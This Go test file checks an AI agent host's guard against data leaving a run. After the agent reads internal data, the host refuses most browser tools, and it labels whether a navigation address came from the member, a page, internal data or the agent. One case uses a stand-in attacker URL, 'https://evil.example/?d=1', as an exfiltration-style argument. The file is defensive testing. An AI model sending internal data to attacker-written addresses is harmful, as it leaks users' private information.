package harness

// D347-D356: once a run has read internal data, a guarded tool (deployments: the browser's) is called only when it is on the list of those that stay, and
// those go only to addresses the member confirms. The HOST knows nothing of browsers: the tools here are fakes with those names. What depends on stored
// rows is on PostgreSQL in tests/integration/dataflow_test.go.

import (
	"context"
	"errors"
	"fmt"
	"strings"
	"testing"
	"time"

	"idp-host/internal/agent"
	"idp-host/internal/agui"
	"idp-host/internal/observability"
	"idp-host/internal/run"
	"idp-host/internal/worker"
	"idp-host/tests/fixtures/fakemcp"
	"idp-host/tests/fixtures/fakemodel"
)

const (
	bOpen     = "browser__browser_open"
	bNavigate = "browser__browser_navigate"
	bFollow   = "browser__browser_follow"
	bSnapshot = "browser__browser_snapshot"
	bLink     = "browser__browser_link"
	bExtract  = "browser__browser_extract"
	bClose    = "browser__browser_close"
	bNew      = "browser__browser_teleport" // a tool somebody adds later and lists nowhere
	webSearch = "web__web_search"
	sandbox   = "sandbox__run"
	connector = "github__issue_read" // the gateway marks it external: it sends content out, and what it returns may be private
)

// flowEnv has the tools of a browsing deployment and its three lists.
func flowEnv(t *testing.T) *env {
	t.Helper()
	e := setup(t)
	schema := `{"type":"object","properties":{"url":{"type":"string"},"session":{"type":"string"},"ref":{"type":"string"},"note":{"type":"string"}}}`
	ro := map[string]any{"readOnlyHint": true}
	add := func(name string, tool fakemcp.Tool) {
		tool.Name, tool.InputSchema = name, schema
		if tool.Handle == nil {
			tool.Handle = func(map[string]any) (string, bool) { return name + " answered", false }
		}
		e.mcp.Tools = append(e.mcp.Tools, tool)
	}
	for _, n := range []string{bOpen, bNavigate, bFollow, "browser__browser_scroll", "browser__browser_back", bClose, bNew, sandbox, "sandbox__ask"} {
		add(n, fakemcp.Tool{})
	}
	for _, n := range []string{bSnapshot, bLink, bExtract, webSearch, "sandbox__read"} {
		add(n, fakemcp.Tool{Annotations: ro})
	}
	add(connector, fakemcp.Tool{Meta: map[string]any{markerKey: true}})
	add("sandbox__fail", fakemcp.Tool{Handle: func(map[string]any) (string, bool) { return "it failed", true }})
	add("sandbox__slow", fakemcp.Tool{Delay: 300 * time.Millisecond})
	add("sandbox__down", fakemcp.Tool{Fail: func(map[string]any) (int, int, string) { return 502, -32603, "upstream down" }})
	add("sandbox__picky", fakemcp.Tool{Refuse: func(map[string]any) string { return "missing properties: 'id'" }})
	gw := e.h.Gateways["edge"]
	gw.ExternalTools = []string{"web__*", "browser__*"}
	gw.ConfirmTools = []string{bOpen, bNavigate, "sandbox__ask"}
	gw.PublicResultTools = []string{"web__*", "browser__*"}
	gw.GuardedTools = []string{"browser__*"}
	gw.AfterInternalTools = []string{bOpen, bNavigate, bSnapshot, bLink, bExtract, bClose}
	return e
}

func flowDef() agent.Definition {
	d := def()
	d.Tools.Allow = []string{agent.AllowAll}
	d.Confirmation = agent.ConfirmationPolicy{Default: agent.ConfirmAuto}
	return d
}

// cleanInput is that of a run that starts without internal data; the run was screened for its outward tools (D44), so that the connector may be called.
func cleanInput() run.Input { return run.Input{ExternalTools: true, InternalData: run.InternalNone} }

func newFlow(in run.Input) *memStore { return newMem(flowDef(), user("look it up"), in) }

func asks(calls ...string) fakemodel.Turn {
	var t fakemodel.Turn
	for _, c := range calls {
		name, args, ok := strings.Cut(c, " ")
		if !ok {
			args = `{}`
		}
		t.ToolCalls = append(t.ToolCalls, fakemodel.Call{Name: name, Args: args})
	}
	return t
}

func says(turns ...fakemodel.Turn) fakemodel.Script {
	return seq(append(turns, fakemodel.Turn{Text: "done"})...)
}

func (e *env) flow(t *testing.T, m *memStore) {
	t.Helper()
	if _, ok := e.h.Store.(*credStore); !ok {
		e.h.Store = m
	}
	if err := e.h.Run(context.Background(), claim); err != nil {
		t.Fatal(err)
	}
}

func called(e *env) string {
	var out []string
	for _, c := range e.mcp.Calls() {
		out = append(out, c.Name)
	}
	return strings.Join(out, " ")
}

// decide is what the member did with every call that waits, and the worker that takes the run again.
func decide(m *memStore, state string) {
	m.mu.Lock()
	defer m.mu.Unlock()
	for _, c := range m.calls {
		if c.State == run.CallPendingConfirmation {
			c.State = state
		}
	}
	m.status, m.rc.Run.Status = run.StatusRunning, run.StatusRunning
}

func denied(m *memStore) map[string]string {
	out := map[string]string{}
	for _, v := range eventsNamed(m, agui.CustomToolDenied) {
		out[v["tool"].(string)] = fmt.Sprint(v["reason"])
	}
	return out
}

func readEvents(m *memStore) []string {
	var out []string
	for _, v := range eventsNamed(m, agui.CustomInternalDataRead) {
		out = append(out, strings.TrimSpace(fmt.Sprint(v["reason"], " ", orBlank(v["tool"]))))
	}
	return out
}

func orBlank(v any) any {
	if v == nil {
		return ""
	}
	return v
}

func answerTo(m *memStore, tool string) agui.Message {
	ids := map[string]string{}
	var out agui.Message
	for _, msg := range m.rc.Messages {
		for _, c := range msg.ToolCalls {
			ids[c.ID] = c.Function.Name
		}
		if msg.Role == agui.RoleTool && ids[msg.ToolCallID] == tool {
			out = msg
		}
	}
	return out
}

// D347, D351: a run that has read nothing internal calls any guarded tool; once it has, only those on the list, and those that need the member still ask.
func TestAfterInternalDataOnlyTheToolsThatStayAreLeft(t *testing.T) {
	stay := map[string]bool{bSnapshot: true, bLink: true, bExtract: true, bClose: true}
	for _, tool := range []string{bFollow, "browser__browser_scroll", "browser__browser_back", bNew, bSnapshot, bLink, bExtract, bClose} {
		e := flowEnv(t)
		e.model.Script = says(asks(tool), asks(sandbox), asks(tool))
		m := newFlow(cleanInput())
		e.flow(t, m)
		want := tool + " " + sandbox
		if stay[tool] {
			want += " " + tool
		}
		if got := called(e); got != want || m.status != run.StatusCompleted {
			t.Errorf("%s: called %q, want %q (%s)", tool, got, want, m.status)
		}
		if reason := denied(m)[tool]; !stay[tool] && reason != "internal_data_read" || stay[tool] && reason != "" {
			t.Errorf("%s: %q", tool, reason)
		}
		if stay[tool] {
			continue
		}
		msg := answerTo(m, tool)
		if !strings.Contains(msg.Error, "already read internal data") || !strings.Contains(msg.Error, bNavigate) || !strings.Contains(msg.Error, bLink) || strings.Contains(msg.Error, bFollow) || msg.Host == nil || msg.Host.Signal != "host:internal_data_read" {
			t.Errorf("%s: the model reads %q %+v", tool, msg.Error, msg.Host)
		}
	}
	for _, tool := range []string{bOpen, bNavigate} {
		e := flowEnv(t)
		e.model.Script = says(asks(sandbox), asks(tool+` {"url":"https://x.example/"}`))
		m := newFlow(cleanInput())
		e.flow(t, m)
		if m.status != run.StatusAwaitingInput || called(e) != sandbox {
			t.Fatalf("%s: %s %q", tool, m.status, called(e))
		}
		decide(m, run.CallConfirmed)
		e.flow(t, m)
		if called(e) != sandbox+" "+tool || m.status != run.StatusCompleted {
			t.Errorf("%s: %s %q", tool, m.status, called(e))
		}
	}
}

// D351: the calls of one message are judged before any of them runs, so an internal call earlier in the message counts as sent.
func TestTheCallsOfOneMessageAreJudgedTogether(t *testing.T) {
	for name, c := range map[string]struct {
		calls  []string
		in     run.Input
		called string
		denied string // a tool that is refused for the rule
	}{
		"internal, then guarded":                   {[]string{sandbox, bFollow}, cleanInput(), sandbox, bFollow},
		"guarded, then internal":                   {[]string{bFollow, sandbox}, cleanInput(), bFollow + " " + sandbox, ""},
		"guarded, internal, guarded":               {[]string{bFollow, sandbox, bNew}, cleanInput(), bFollow + " " + sandbox, bNew},
		"a public one, then guarded":               {[]string{webSearch, bFollow}, cleanInput(), webSearch + " " + bFollow, ""},
		"an internal one that does not exist":      {[]string{"sandbox__nothing", bFollow}, cleanInput(), bFollow, ""},
		"an internal one refused by another rule":  {[]string{connector, bFollow}, run.Input{InternalData: run.InternalNone}, bFollow, ""}, // D51: the run was not screened
		"internal, then a tool that stays":         {[]string{sandbox, bLink}, cleanInput(), sandbox + " " + bLink, ""},
		"an internal one that waits, then guarded": {[]string{"sandbox__ask", bFollow}, cleanInput(), "", bFollow},
	} {
		e := flowEnv(t)
		e.model.Script = says(asks(c.calls...))
		m := newFlow(c.in)
		e.flow(t, m)
		if got := called(e); got != c.called {
			t.Errorf("%s: called %q, want %q", name, got, c.called)
		}
		var by []string
		for tool, reason := range denied(m) {
			if reason == "internal_data_read" {
				by = append(by, tool)
			}
		}
		if strings.Join(by, " ") != c.denied {
			t.Errorf("%s: refused %v, want %q", name, by, c.denied)
		}
	}
	// a tool of the caller is internal whatever name the caller gave it
	e := flowEnv(t)
	e.model.Script = says(asks("web__x", bFollow))
	in := cleanInput()
	in.Tools = []agui.Tool{{Name: "web__x", Description: "d"}}
	m := newFlow(in)
	e.flow(t, m)
	if called(e) != "" || denied(m)[bFollow] != "internal_data_read" {
		t.Errorf("a frontend tool named like a public one: %q %v", called(e), denied(m))
	}
	if got := readEvents(m); len(got) != 1 || got[0] != "tool_call web__x" {
		t.Errorf("%v", got)
	}
}

// D350: what marks is that the call was sent; that it failed, or did not answer, tells a page as much as an answer does.
func TestAnInternalCallMarksWhateverBecomesOfIt(t *testing.T) {
	for _, tool := range []string{"sandbox__fail", "sandbox__slow", "sandbox__down", "sandbox__picky", connector} {
		e := flowEnv(t)
		e.h.ToolTimeout = 100 * time.Millisecond
		e.model.Script = says(asks(tool), asks(bFollow))
		m := newFlow(cleanInput())
		e.flow(t, m)
		if called(e) != tool || denied(m)[bFollow] != "internal_data_read" {
			t.Errorf("%s: called %q, refused %v", tool, called(e), denied(m))
		}
	}
	for _, c := range []struct{ tool, state string }{{"sandbox__ask", run.CallRejected}, {"sandbox__ask", run.CallExpired}} {
		e := flowEnv(t)
		e.model.Script = says(asks(c.tool), asks(bFollow))
		m := newFlow(cleanInput())
		e.flow(t, m)
		decide(m, c.state)
		e.flow(t, m)
		if called(e) != bFollow || len(readEvents(m)) != 0 {
			t.Errorf("%s %s: nothing was sent, and the run counts as marked: %q %v", c.tool, c.state, called(e), denied(m))
		}
	}
	e := flowEnv(t)
	e.model.Script = says(asks("sandbox__nothing"), asks(webSearch), asks(bFollow))
	m := newFlow(cleanInput())
	e.flow(t, m)
	if called(e) != webSearch+" "+bFollow || len(readEvents(m)) != 0 {
		t.Errorf("a call that was denied, and a public one: %q %v", called(e), readEvents(m))
	}
}

// D348: the HOST's own tools are internal: a passage of a document, a page of a skill, what a sub-agent says.
func TestTheHostsOwnToolsAreInternal(t *testing.T) {
	t.Run("knowledge", func(t *testing.T) {
		e, _ := knowEnv(t, handbook())
		f := flowEnv(t)
		e.mcp.Tools, e.h.Gateways = f.mcp.Tools, map[string]*Gateway{"edge": e.h.Gateways["edge"]}
		copyLists(e, f)
		d := flowDef()
		d.Context = knowDef().Context
		e.model.Script = says(asks(bFollow), asks(`knowledge__search {"query":"returns"}`), asks(bFollow))
		m := newMem(d, user("look it up"), run.Input{InternalData: run.InternalNone})
		runKnow(t, e, m)
		if called(e) != bFollow || denied(m)[bFollow] != "internal_data_read" || fmt.Sprint(readEvents(m)) != "[tool_call knowledge__search]" {
			t.Errorf("%q %v %v", called(e), denied(m), readEvents(m))
		}
	})
	t.Run("resource", func(t *testing.T) {
		e := flowEnv(t)
		e.model.Script = says(asks(`resource__read {"skill":"tariffs","name":"table"}`), asks(bFollow))
		m := newFlow(cleanInput())
		m.rc.Release.Skills = []agent.EmbeddedSkill{{Name: "tariffs", Version: 1, Definition: agent.SkillDefinition{Instructions: "x", Resources: []agent.Resource{{Name: "table", MediaType: "text/plain", Content: "5%", OnDemand: true}}}}}
		e.flow(t, m)
		if called(e) != "" || denied(m)[bFollow] != "internal_data_read" {
			t.Errorf("%q %v", called(e), denied(m))
		}
	})
	t.Run("sub-agent", func(t *testing.T) {
		e := flowEnv(t)
		e.model.Script = says(asks(`agent__helper {"input":"go"}`), asks(bFollow))
		m := newFlow(cleanInput())
		m.rc.Release = flowParent()
		e.flow(t, m)
		for id, in := range m.inputs {
			if in.InternalDataRead {
				t.Error("the child of a run that had read nothing internal starts marked")
			}
			m.childEnds(id, run.StatusCompleted, "42", "")
		}
		e.flow(t, m)
		if called(e) != "" || denied(m)[bFollow] != "internal_data_read" || fmt.Sprint(readEvents(m)) != "[tool_call agent__helper]" {
			t.Errorf("the parent after it delegated: %q %v %v", called(e), denied(m), readEvents(m))
		}
	})
	t.Run("in a group of calls that only read", func(t *testing.T) {
		e := flowEnv(t)
		e.model.Script = says(asks(bSnapshot, "sandbox__read", bLink), asks(bFollow))
		m := newFlow(cleanInput())
		e.flow(t, m)
		if len(e.mcp.Calls()) != 3 || denied(m)[bFollow] != "internal_data_read" || fmt.Sprint(readEvents(m)) != "[tool_call sandbox__read]" {
			t.Errorf("%q %v %v", called(e), denied(m), readEvents(m))
		}
	})
}

func copyLists(to, from *env) {
	a, b := to.h.Gateways["edge"], from.h.Gateways["edge"]
	a.ExternalTools, a.ConfirmTools, a.PublicResultTools, a.GuardedTools, a.AfterInternalTools = b.ExternalTools, b.ConfirmTools, b.PublicResultTools, b.GuardedTools, b.AfterInternalTools
}

func flowParent() *agent.Document {
	doc := subagentRelease(2)
	d := flowDef()
	d.Subagents, d.Limits.MaxSubagentDepth = doc.Definition.Subagents, 2
	d.Normalize()
	doc.Definition = d
	return doc
}

// D352: a child is told whether its parent had read internal data when it delegated.
func TestAChildIsToldWhetherItsParentHadReadInternalData(t *testing.T) {
	for name, c := range map[string]struct {
		in    run.Input
		turns []fakemodel.Turn
		want  map[string]bool // by the task of the child
	}{
		"a clean parent":                {cleanInput(), []fakemodel.Turn{asks(`agent__helper {"input":"a"}`)}, map[string]bool{"a": false}},
		"a parent that starts marked":   {run.Input{InternalData: run.InternalContext}, []fakemodel.Turn{asks(`agent__helper {"input":"a"}`)}, map[string]bool{"a": true}},
		"a parent of an older version":  {run.Input{}, []fakemodel.Turn{asks(`agent__helper {"input":"a"}`)}, map[string]bool{"a": true}},
		"a parent that read before":     {cleanInput(), []fakemodel.Turn{asks(sandbox), asks(`agent__helper {"input":"a"}`)}, map[string]bool{"a": true}},
		"two of one message":            {cleanInput(), []fakemodel.Turn{asks(`agent__helper {"input":"a"}`, `agent__helper {"input":"b"}`)}, map[string]bool{"a": false, "b": true}},
		"a parent that searched before": {cleanInput(), []fakemodel.Turn{asks(webSearch), asks(`agent__helper {"input":"a"}`)}, map[string]bool{"a": false}},
	} {
		e := flowEnv(t)
		e.model.Script = says(c.turns...)
		m := newFlow(c.in)
		m.rc.Release = flowParent()
		e.flow(t, m)
		got := map[string]bool{}
		for _, in := range m.inputs {
			got[in.Input] = in.InternalDataRead
		}
		if fmt.Sprint(got) != fmt.Sprint(c.want) {
			t.Errorf("%s: %v, want %v", name, got, c.want)
		}
	}
}

// D349, D353, D354: a run that starts marked says why, once; a value nobody knows, or none, counts as marked.
func TestARunThatStartsMarkedSaysWhyOnce(t *testing.T) {
	for stored, reason := range map[string]string{run.InternalAttachments: "attachments", run.InternalContext: "context", run.InternalRefresh: "context_refresh", run.InternalExecution: "execution_ref", run.InternalPeer: "a2a",
		run.InternalMessages: "caller_messages", run.InternalThread: "earlier_run", run.InternalParent: "parent_run", "": "not_recorded", "a word of a later version": "not_recorded"} {
		e := flowEnv(t)
		e.model.Script = says(asks(bFollow), asks(bNavigate+` {"url":"https://x.example/"}`), asks(sandbox))
		m := newFlow(run.Input{ExternalTools: true, InternalData: stored})
		e.flow(t, m)
		decide(m, run.CallConfirmed)
		e.flow(t, m)
		if called(e) != bNavigate+" "+sandbox || denied(m)[bFollow] != "internal_data_read" {
			t.Errorf("%q: called %q, refused %v", stored, called(e), denied(m))
		}
		if got := readEvents(m); len(got) != 1 || got[0] != reason {
			t.Errorf("%q: said %v, want %s once", stored, got, reason)
		}
	}
	// a clean run says it when it happens, once, with the call
	e := flowEnv(t)
	e.model.Script = says(asks(bFollow), asks(sandbox), asks(sandbox), asks(bNavigate+` {"url":"https://x.example/"}`), asks(sandbox))
	m := newFlow(cleanInput())
	e.flow(t, m)
	decide(m, run.CallConfirmed)
	e.flow(t, m)
	ev := eventsNamed(m, agui.CustomInternalDataRead)
	if len(ev) != 1 || ev[0]["reason"] != "tool_call" || ev[0]["tool"] != sandbox || ev[0]["toolCallId"] == "" || ev[0]["toolCallId"] == nil {
		t.Errorf("%v", ev)
	}
	// it is written before the call is answered: a stream that is cut in between has it
	types := strings.Join(m.types(), ",")
	if strings.Index(types, agui.CustomInternalDataRead) < strings.Index(types, "TOOL_CALL_RESULT") {
		t.Errorf("before the first answer, which is the page's: %s", types)
	}
	// a run that is offered no guarded tool says nothing: the rule changes nothing for it
	e = flowEnv(t)
	d := flowDef()
	d.Tools.Allow = []string{sandbox}
	e.model.Script = says(asks(sandbox))
	m = newMem(d, user("x"), cleanInput())
	e.flow(t, m)
	if len(readEvents(m)) != 0 || called(e) != sandbox {
		t.Errorf("%v", readEvents(m))
	}
}

// D350: the mark is made again from the stored rows at every claim.
func TestTheMarkIsMadeAgainAtEveryClaim(t *testing.T) {
	// after a confirmation
	e := flowEnv(t)
	e.model.Script = says(asks(sandbox), asks(bNavigate+` {"url":"https://x.example/"}`), asks(bFollow))
	m := newFlow(cleanInput())
	e.flow(t, m)
	decide(m, run.CallConfirmed)
	e.flow(t, m)
	if called(e) != sandbox+" "+bNavigate || denied(m)[bFollow] != "internal_data_read" || len(readEvents(m)) != 1 {
		t.Errorf("after a confirmation: %q %v %v", called(e), denied(m), readEvents(m))
	}
	// after a worker that stopped: whatever state it left the internal call in, once that call was sent
	for _, state := range []string{run.CallExecuting, run.CallDone, run.CallFailed, run.CallFrontend} {
		e := flowEnv(t)
		e.model.Script = says(asks(sandbox), asks(bFollow))
		m := newFlow(cleanInput())
		m.rc.Run.StepCount = 1
		m.rc.Messages = append(m.rc.Messages, agui.Message{ID: "a1", Role: agui.RoleAssistant, ToolCalls: []agui.ToolCall{{ID: "c1", Type: "function", Function: agui.FunctionCall{Name: sandbox, Arguments: "{}"}}}})
		m.calls["c1"] = &run.ToolCall{RunID: "run_1", ID: "c1", Step: 1, MessageID: "a1", Tool: sandbox, Arguments: "{}", State: state}
		if state != run.CallExecuting {
			m.calls["c1"].FinishedAt = time.Now()
			m.rc.Messages = append(m.rc.Messages, agui.Message{ID: "tool_c1", Role: agui.RoleTool, ToolCallID: "c1", Content: "x"})
		}
		e.flow(t, m)
		if called(e) != "" || denied(m)[bFollow] != "internal_data_read" {
			t.Errorf("%s: called %q, refused %v", state, called(e), denied(m))
		}
	}
}

// D351: a call that is about to be sent is judged again: its row can be CONFIRMED from a time when the run was not marked, or from an older worker.
func TestAGuardedCallIsJudgedAgainBeforeItIsSent(t *testing.T) {
	for name, tool := range map[string]string{"left by an older worker": bFollow, "the member confirmed it": bNew} {
		e := flowEnv(t)
		e.model.Script = says(asks(sandbox, tool))
		m := newFlow(cleanInput())
		m.rc.Run.StepCount = 1
		m.rc.Messages = append(m.rc.Messages, agui.Message{ID: "a1", Role: agui.RoleAssistant, ToolCalls: []agui.ToolCall{
			{ID: "c1", Type: "function", Function: agui.FunctionCall{Name: sandbox, Arguments: "{}"}}, {ID: "c2", Type: "function", Function: agui.FunctionCall{Name: tool, Arguments: "{}"}}}},
			agui.Message{ID: "tool_c1", Role: agui.RoleTool, ToolCallID: "c1", Content: "secret"})
		m.calls["c1"] = &run.ToolCall{RunID: "run_1", ID: "c1", Step: 1, MessageID: "a1", Tool: sandbox, Arguments: "{}", State: run.CallDone, FinishedAt: time.Now()}
		m.calls["c2"] = &run.ToolCall{RunID: "run_1", ID: "c2", Step: 1, MessageID: "a1", Tool: tool, Arguments: "{}", State: run.CallConfirmed, DecidedBy: "alice"}
		e.flow(t, m)
		if called(e) != "" || m.calls["c2"].State != run.CallDenied || denied(m)[tool] != "internal_data_read" || m.status != run.StatusCompleted {
			t.Errorf("%s: called %q, %s, refused %v, %s", name, called(e), m.calls["c2"].State, denied(m), m.status)
		}
		if msg := answerTo(m, tool); !strings.Contains(msg.Error, "already read internal data") {
			t.Errorf("%s: %+v", name, msg)
		}
	}
}

// D353: a mark that cannot be read ends the turn, before the model or a tool is asked anything.
func TestAMarkThatCannotBeReadEndsTheTurn(t *testing.T) {
	e := flowEnv(t)
	e.model.Script = says(asks(bFollow))
	m := newFlow(cleanInput())
	m.flowErr = errors.New("the database is gone")
	e.h.Store = m
	if err := e.h.Run(context.Background(), claim); !errors.Is(err, m.flowErr) {
		t.Fatalf("%v", err)
	}
	if called(e) != "" || len(m.steps) != 0 || m.status != run.StatusRunning {
		t.Errorf("%q, %d steps, %s", called(e), len(m.steps), m.status)
	}
}

// D347: without the lists nothing changes: no refusal, no event, no field.
func TestWithoutTheListsNothingChanges(t *testing.T) {
	e := flowEnv(t)
	gw := e.h.Gateways["edge"]
	gw.PublicResultTools, gw.GuardedTools, gw.AfterInternalTools = nil, nil, nil
	e.model.Script = says(asks(sandbox, bFollow), asks(bFollow), asks(bNavigate+` {"url":"https://x.example/"}`))
	m := newFlow(run.Input{ExternalTools: true})
	e.flow(t, m)
	if called(e) != sandbox+" "+bFollow+" "+bFollow || len(denied(m)) != 0 || len(readEvents(m)) != 0 {
		t.Errorf("%q %v %v", called(e), denied(m), readEvents(m))
	}
	req := eventsNamed(m, agui.CustomConfirmationRequired)
	if len(req) != 1 || req[0]["internalDataRead"] != nil || req[0]["addressOrigin"] != nil {
		t.Errorf("%v", req)
	}
}

// D354: the sentence names the tools of the configuration, never a name written in Go.
func TestTheRefusalNamesTheToolsOfTheConfiguration(t *testing.T) {
	e := flowEnv(t)
	for i := range e.mcp.Tools {
		e.mcp.Tools[i].Name = strings.ReplaceAll(e.mcp.Tools[i].Name, "browser__browser_", "pages__")
	}
	gw := e.h.Gateways["edge"]
	gw.PublicResultTools, gw.GuardedTools, gw.ConfirmTools = []string{"pages__*"}, []string{"pages__*"}, []string{"pages__navigate"}
	gw.AfterInternalTools = []string{"pages__navigate", "pages__link", "pages__not_there"}
	e.model.Script = says(asks(sandbox), asks("pages__follow"))
	m := newFlow(cleanInput())
	e.flow(t, m)
	text := answerTo(m, "pages__follow").Error
	for _, want := range []string{"already read internal data", "pages__navigate", "pages__link", "confirm"} {
		if !strings.Contains(text, want) {
			t.Errorf("no %q in %q", want, text)
		}
	}
	if strings.Contains(text, "browser") || strings.Contains(text, "pages__not_there") {
		t.Errorf("%q", text)
	}
	// with nothing left it still says why
	gw.AfterInternalTools = nil
	m = newFlow(cleanInput())
	e.flow(t, m)
	if text := answerTo(m, "pages__follow").Error; !strings.Contains(text, "already read internal data") || strings.Contains(text, "pages__") {
		t.Errorf("%q", text)
	}
}

// D354: with the real Metrics: the interface is asked for, so a method that is not quite it would be a series that is silently absent.
func TestMarkedRunsAndRefusedCallsAreCounted(t *testing.T) {
	e := flowEnv(t)
	reg := observability.NewMetrics()
	e.h.Metrics = worker.NewMetrics(reg)
	e.model.Script = says(asks(sandbox, bFollow), asks(sandbox), asks(bFollow))
	e.flow(t, newFlow(cleanInput()))
	e.flow(t, newFlow(run.Input{ExternalTools: true, InternalData: run.InternalThread}))
	var b strings.Builder
	reg.Write(&b)
	for _, want := range []string{`idp_host_internal_data_read_total{reason="tool_call"} 1`, `idp_host_internal_data_read_total{reason="earlier_run"} 1`, `idp_host_internal_data_refused_total{reason="internal_data_read"} 4`} {
		if !strings.Contains(b.String(), want+"\n") {
			t.Errorf("missing %s", want)
		}
	}
}

// D351: a group of calls that run at once judges each again too, whatever classify said of them.
func TestAGroupJudgesItsCallsAgainBeforeItSendsThem(t *testing.T) {
	e := flowEnv(t)
	m := newFlow(cleanInput())
	e.h.Store = m
	e.h.defaults()
	ctx := context.Background()
	tr := &turn{h: e.h, ctx: ctx, callCtx: ctx, claim: claim, rc: &m.rc, def: m.rc.Release.Definition, gateway: e.h.Gateways["edge"], lg: newLoopGuard(), limits: e.h.limitsFor(m.rc.Release.Definition),
		visible: map[string]bool{bFollow: true, bLink: true}, readOnly: map[string]bool{bFollow: true, bLink: true}, flow: flowState{gw: e.h.Gateways["edge"], read: run.InternalContext}}
	var calls []run.ToolCall
	for _, tool := range []string{bLink, bFollow} {
		c := run.ToolCall{RunID: "run_1", ID: "c_" + tool, Step: 1, MessageID: "a1", Tool: tool, Arguments: "{}", State: run.CallConfirmed}
		m.calls[c.ID] = &c
		calls = append(calls, c)
	}
	if tr.groupEnd(calls, 0) != 2 {
		t.Fatal("setup: the two should be a group")
	}
	if err := tr.executeGroup(calls); err != nil {
		t.Fatal(err)
	}
	if called(e) != bLink || m.calls["c_"+bFollow].State != run.CallDenied || denied(m)[bFollow] != "internal_data_read" {
		t.Errorf("%q %s %v", called(e), m.calls["c_"+bFollow].State, denied(m))
	}
}

// ---- D355, D356: who wrote the address

const addr = "https://shop.example/item?id=7"

func hosted(id, call, tool, content, errText string) []agui.Message {
	return []agui.Message{{ID: "a_" + id, Role: agui.RoleAssistant, ToolCalls: []agui.ToolCall{{ID: call, Type: "function", Function: agui.FunctionCall{Name: tool, Arguments: "{}"}}}},
		{ID: "t_" + id, Role: agui.RoleTool, ToolCallID: call, Content: content, Error: errText, Host: &agui.HostMeta{Run: "run_0"}}}
}

// origin asks for a navigation in a run with this thread and returns the confirmation the member is asked for.
func origin(t *testing.T, change func(m *memStore), args string) map[string]any {
	t.Helper()
	e := flowEnv(t)
	m := newMem(flowDef(), user("look it up"), cleanInput())
	if change != nil {
		change(m)
	}
	n := 0
	for _, msg := range m.rc.Messages {
		if msg.Role == agui.RoleAssistant {
			n++
		}
	}
	e.model.Script = seqAfter(n, asks(bNavigate+" "+args), fakemodel.Turn{Text: "done"})
	e.flow(t, m)
	req := eventsNamed(m, agui.CustomConfirmationRequired)
	if len(req) != 1 {
		t.Fatalf("%d confirmations (%s)", len(req), m.status)
	}
	return req[0]
}

func TestWhoWroteTheAddressIsSaid(t *testing.T) {
	thread := func(msgs ...agui.Message) func(*memStore) {
		return func(m *memStore) { m.rc.Messages = append(msgs, m.rc.Messages...) }
	}
	says := func(text string) func(*memStore) {
		return func(m *memStore) { m.rc.Messages[0].Content = text }
	}
	for _, c := range []struct {
		name   string
		change func(*memStore)
		args   string // "" is the address alone
		want   string
	}{
		{"the member wrote it", says("open " + addr + ", please"), "", "member"},
		{"a page has it", thread(hosted("1", "c1", webSearch, "1. "+addr+"\n2. https://y.example/", "")...), "", "page"},
		{"a page of the browser has it", thread(hosted("1", "c1", bLink, addr, "")...), "", "page"},
		{"an internal result has it", thread(hosted("1", "c1", sandbox, "supplier: "+addr, "")...), "", "internal"},
		{"a connector's result has it", thread(hosted("1", "c1", connector, addr, "")...), "", "internal"},
		{"the words of an internal error have it", thread(hosted("1", "c1", sandbox, "", "no access to "+addr)...), "", "internal"},
		{"a passage of a document has it", thread(hosted("1", "c1", "knowledge__search", addr, "")...), "", "internal"},
		{"the run's context has it", func(m *memStore) {
			m.rc.Run.Input.Context = []agui.Context{{Description: "idp.workspace/item", Value: `{"title":"x","url":"` + addr + `"}`}}
		}, "", "internal"},
		{"nobody has it", nil, "", "agent"},
		{"only the model said it", thread(agui.Message{ID: "a0", Role: agui.RoleAssistant, Content: "I could open " + addr}), "", "agent"},
		{"the member's comes before the page's", func(m *memStore) {
			m.rc.Messages[0].Content = addr
			m.rc.Messages = append(hosted("1", "c1", webSearch, addr, ""), m.rc.Messages...)
		}, "", "member"},
		{"the page's comes before the internal one", thread(append(hosted("1", "c1", sandbox, addr, ""), hosted("2", "c2", webSearch, addr, "")...)...), "", "page"},
		{"the member wrote only its beginning", says("open https://shop.example/item?id= and see"), "", "agent"},
		{"the member wrote a longer one", says("open " + addr + "5"), "", "agent"},
		{"it differs in a capital", says("open https://Shop.example/item?id=7"), "", "agent"},
		// what a tool that failed says is not a page: such words repeat what the call asked for
		{"the error of a public tool repeats it", thread(hosted("1", "c1", webSearch, "cannot open "+addr, "the tool reported an error")...), "", "agent"},
		{"a page cut in the middle of an address", thread(hosted("1", "c1", webSearch, "see "+addr+"\n[truncated: 40 of 900 bytes shown; narrow the output]", "")...), "", "agent"},
		// a tool message the HOST did not write is the caller's: the name of the tool is too
		{"the caller's own tool with a public name", thread(agui.Message{ID: "a0", Role: agui.RoleAssistant, ToolCalls: []agui.ToolCall{{ID: "c0", Type: "function", Function: agui.FunctionCall{Name: "web__x", Arguments: "{}"}}}},
			agui.Message{ID: "t0", Role: agui.RoleTool, ToolCallID: "c0", Content: addr}), "", "internal"},
		// the "user" of a sub-agent is its parent, that of A2A another agent, that of a flow the flow
		{"a user message no member wrote", func(m *memStore) {
			m.rc.Messages[0].Content = "open " + addr
			m.notMember = map[string]bool{"u1": true}
		}, "", "agent"},
		{"two addresses, the weaker is said", says("open " + addr), `{"url":"` + addr + `","note":"https://evil.example/?d=1"}`, "agent"},
		{"two addresses, both the member's", says(addr + " and https://y.example/"), `{"url":"` + addr + `","note":"https://y.example/"}`, "member"},
		{"an address in capitals is one", nil, `{"url":"HTTPS://EVIL.example/?d=1"}`, "agent"},
	} {
		args := c.args
		if args == "" {
			args = `{"session":"s1","url":"` + addr + `"}`
		}
		got := origin(t, c.change, args)
		if got["addressOrigin"] != c.want || got["internalDataRead"] != false {
			t.Errorf("%s: %v (internal data read: %v), want %s", c.name, got["addressOrigin"], got["internalDataRead"], c.want)
		}
	}
	// no address among the arguments: nothing is said of one
	if got := origin(t, nil, `{"session":"s1"}`); got["addressOrigin"] != nil || got["internalDataRead"] != false {
		t.Errorf("%v", got)
	}
	// a marked run says so on the same event
	if got := origin(t, func(m *memStore) { m.rc.Run.Input.InternalData = run.InternalContext }, `{"url":"`+addr+`"}`); got["internalDataRead"] != true || got["addressOrigin"] != "agent" {
		t.Errorf("%v", got)
	}
	// and so does a call that comes after an internal one of its own message
	e := flowEnv(t)
	e.model.Script = seq(asks(sandbox, bNavigate+` {"url":"`+addr+`"}`))
	m := newFlow(cleanInput())
	e.flow(t, m)
	if req := eventsNamed(m, agui.CustomConfirmationRequired); len(req) != 1 || req[0]["internalDataRead"] != true {
		t.Errorf("%v", req)
	}
